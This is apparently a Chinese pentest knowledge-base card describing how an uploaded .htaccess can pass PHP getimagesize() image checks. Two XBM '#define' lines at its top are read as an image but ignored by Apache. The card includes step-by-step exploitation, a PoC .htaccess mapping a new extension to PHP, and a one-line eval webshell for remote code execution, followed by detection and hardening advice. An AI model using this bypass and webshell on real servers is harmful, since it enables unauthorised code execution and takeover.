---
id: web-generic-file-upload-htaccess-xbm-header-getimagesize-bypass
title: 上传 .htaccess 过 getimagesize 图片校验：顶部加 XBM 文本头两行
type: scenario
domain: web
path: web/generic/file-upload
technique: htaccess-xbm-header-getimagesize-bypass
tags:
- file-upload
- php
- htaccess
- getimagesize
- xbm
- image-check-bypass
- webshell
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1301
  verified_at: '2026-12-15T10:49:16+08:00'
  notes: '已对照原文核对；原文仅两行 #define test_width 16/#define test_height 7 与 # 在 .htaccess 为注释的描述已如实收录，未虚构 PoC 结果；dedup 与 htaccess+UTF-16BE zend.multibyte 卡的差异（本卡仅 getimagesize 校验绕过要点）成立；非组件类无版本字段。'
url: /docs/web/generic/file-upload/web-generic-file-upload-htaccess-xbm-header-getimagesize-bypass/
draft: false
kb_aliases:
- .htaccess 过 getimagesize
- XBM 头绕过 getimagesize
- XBM 注释行上传
- getimagesize 图片类型校验绕过
- null
---

## 一句话结论

上传接口若只对文件内容做 `getimagesize()`（或同类图片头）校验，而允许落盘 `.htaccess`，可在 `.htaccess` 顶部加 XBM 文本图片头的两行——`#define test_width 16` 与 `#define test_height 7`——`getimagesize()` 会把它识别为合法的 XBM 图片（IMAGETYPE_XBM）并返回尺寸；而 `#` 在 `.htaccess` 里是注释行，对 Apache 指令无影响，`.htaccess` 仍可正常生效。

## 原理

- **getimagesize 按文件头识别格式**：PHP 的 `getimagesize()`/`getimagesizefromstring()` 通过魔数/文件头判断类型。XBM（X BitMap）是纯文本 C 风格格式，合法识别只要文件里出现形如 `#define <name>_width <n>`、`#define <name>_height <n>` 的两行即可被判定为 XBM 并给出尺寸（不要求文件是完整位图数据）。
- **.htaccess 注释兼容**：Apache 配置中 `#` 开头到行尾是注释，把上述两行放在 `.htaccess` 文件开头不会破坏后续指令（`AddType`、`php_value`、`ErrorDocument` 等）。
- **为什么有绕过意义**：上传点的后缀黑名单/白名单可能已放行 `.htaccess`（或只按内容做图片校验），常见的「用 getimagesize 确认是图片才允许保存」逻辑会被这两行注释骗过：既不是真图片，又是合法 Apache 配置。
- **前提是 .htaccess 本身可用**：Apache + mod_php 且 `AllowOverride` 允许 `FileInfo`/`Options`（或 `All`）时，上传目录的 `.htaccess` 生效（Nginx 无 .htaccess，改走 `.user.ini` 等）。
- 配合 `.htaccess` 的常见后续：`AddType application/x-httpd-php .xxx` 让新后缀按 PHP 解析，`AddHandler`/`SetHandler` 改写处理程序，`php_value auto_prepend_file` 等，再上传同目录的可执行内容完成 RCE。

## 触发条件

- 上传接口允许保存 `.htaccess`（无严格后缀白名单，或 dotfile 未拦）到 Web 可访问目录。
- 上传校验包含 `getimagesize()` 一类图片内容检查（或需要伪造图片类型），且校验的是文件头而非重编码。
- Apache 允许 `.htaccess` 生效（AllowOverride FileInfo/Options/All），mod_php 或可配置的处理程序。
- 上传目录可被 Web 访问。

## 利用步骤

1. 确认上传点：能否上传 `.htaccess`、是否做 `getimagesize()` 校验（可先用普通 .htaccess 看是否被拒）。
2. 构造 `.htaccess`：前两行放 XBM 头注释，后面接要生效的 Apache 指令：
   ```apache
   #define test_width 16
   #define test_height 7
   AddType application/x-httpd-php .xxx
   ```
   （`#define ...` 两行会被 `#` 注释掉，不影响后面的指令。）
3. 上传 `.htaccess`，确认通过内容校验并落盘。
4. 上传内容文件（如 `shell.xxx`，内容 `<?php @eval($_POST['1']);?>`），解析规则生效后访问执行。

## PoC

```apache
# .htaccess：前两行 XBM 头过 getimagesize，后面是真正的 Apache 指令
#define test_width 16
#define test_height 7
AddType application/x-httpd-php .xxx
```

```bash
# 本地验证 XBM 头可被 getimagesize 识别（php -r）
php -r '$f=tempnam(sys_get_temp_dir(),"x"); file_put_contents($f,"#define test_width 16\n#define test_height 7\n"); var_dump(getimagesize($f));'
# 预期被识别为 XBM 图片并返回尺寸（具体以目标 PHP 版本实现为准）
```

## 变体与关联

- 变体：`#define` 两行的名字前缀任意（`test_width`/`test_height` 成对即可），尺寸值任意；配合其他 `.htaccess` 利用指令（AddType、AddHandler/SetHandler、auto_prepend_file）。
- 关联：[[web-php-rce-htaccess-utf16be-zend-multibyte-xbm-upload-webshell]]（.htaccess + zend.multibyte + UTF-16BE 马的整链，同样用 XBM 头过 getimagesize）；[[web-generic-file-upload-monitorr-cve-2024-0713-getimagesize-php-polyglot]]（JPEG+PHP polyglot 过 getimagesize 后 getshell）；[[web-generic-file-upload-htaccess-handler-override]]、[[web-generic-file-upload-htaccess-auto-append-php-filter-base64]]（其他 .htaccess 指令利用）。
- 边界：`exif_imagetype` 等其他校验函数对 XBM 的行为需按实际实现确认；若校验后内容会被重编码（GD/ImageMagick）则该法失效。

## 检测与防御

- 上传端：禁止 dotfile/`.htaccess` 上传；后缀白名单 + 重命名落盘；内容检查不要只信 `getimagesize()`（图片校验后重编码或做多格式魔数校验），对文本类「图片」直接拒绝。
- 服务端：上传目录 `AllowOverride None`（禁止 .htaccess 生效）；上传目录禁用 PHP 解析（`php_admin_flag engine off`）；Nginx 部署不读取 .htaccess，检查 .user.ini 等替代文件。
- 检测：上传目录出现 `.htaccess`/`.user.ini`；文件以 `#define` 开头但扩展名非图片；.htaccess 含 `AddType ... php`、`SetHandler`、`php_value`。
